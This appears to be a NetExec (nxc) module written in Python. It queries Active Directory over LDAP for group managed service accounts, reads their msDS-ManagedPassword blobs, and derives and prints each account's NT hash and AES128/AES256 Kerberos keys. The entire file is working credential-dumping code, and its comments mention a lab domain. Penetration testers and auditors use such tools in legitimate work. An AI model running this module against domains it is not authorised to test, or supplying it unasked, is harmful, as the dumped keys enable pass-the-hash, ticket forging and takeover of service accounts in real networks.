from binascii import hexlify
from impacket.ldap import ldap as ldap_impacket
from impacket.krb5.crypto import string_to_key, Enctype
from Cryptodome.Hash import MD4
from nxc.helpers.misc import CATEGORY
from nxc.logger import nxc_logger
from nxc.parsers.ldap_results import parse_result_attributes
from nxc.protocols.ldap.gmsa import MSDS_MANAGEDPASSWORD_BLOB


# Adapted From Starscream007: https://github.com/Starscream007/gMSA-decoder/tree/main

class NXCModule:
    name = "gMSA-decode"
    description = "Reads msDS-ManagedPassword and decodes NT hash + AES128/AES256 Kerberos keys"
    supported_protocols = ["ldap"]
    category = CATEGORY.CREDENTIAL_DUMPING

    def options(self, context, module_options):
        pass

    def on_login(self, context, connection):
        search_filter = "(objectClass=msDS-GroupManagedServiceAccount)"

        try:
            context.log.debug(f"Search Filter={search_filter}")
            resp = connection.ldap_connection.search(
                searchFilter=search_filter,
                attributes=["sAMAccountName", "msDS-ManagedPassword"],
                sizeLimit=0,
            )
        except ldap_impacket.LDAPSearchError as e:
            if e.getErrorString().find("sizeLimitExceeded") >= 0:
                context.log.debug("sizeLimitExceeded exception caught, processing partial results")
                resp = e.getAnswers()
            else:
                nxc_logger.debug(e)
                return False

        if not resp:
            context.log.fail("No gMSA accounts found")
            return False

        accounts = parse_result_attributes(resp)
        context.log.debug(f"Found {len(accounts)} gMSA account(s)")

        found_any = False
        for acc in accounts:
            sam = acc.get("sAMAccountName", "Unknown")

            if "msDS-ManagedPassword" not in acc:
                context.log.display(f"Account: {sam} — msDS-ManagedPassword not readable (no permission)")
                continue

            found_any = True
            blob = MSDS_MANAGEDPASSWORD_BLOB()
            blob.fromString(acc["msDS-ManagedPassword"])
            current_password = blob["CurrentPassword"][:-2]

            md4 = MD4.new()
            md4.update(current_password)
            nt_hash = hexlify(md4.digest()).decode("utf-8")

            base_dn = connection.ldap_connection._baseDN  # e.g. DC=pong,DC=htb
            fqdn = ".".join(part.split("=")[1] for part in base_dn.split(",") if part.upper().startswith("DC="))
            realm = fqdn.upper()  # PONG.HTB
            account_name = sam.rstrip("$").lower()
            salt = f"{realm}host{account_name}.{fqdn.lower()}"
            salt_bytes = salt.encode("utf-8")

            pwd_utf8 = current_password.decode("utf-16-le", "replace").encode("utf-8")
            aes128 = string_to_key(Enctype.AES128, pwd_utf8, salt_bytes, b"\x00\x00\x10\x00").contents.hex()
            aes256 = string_to_key(Enctype.AES256, pwd_utf8, salt_bytes, b"\x00\x00\x10\x00").contents.hex()

            context.log.success(f"Account: {sam}")
            context.log.highlight(f"  NT Hash : {nt_hash}")
            context.log.highlight(f"  AES128  : {aes128}")
            context.log.highlight(f"  AES256  : {aes256}")

        if not found_any:
            context.log.fail("No readable gMSA passwords found (current account likely not in PrincipalsAllowedToRetrieveManagedPassword)")

        return True
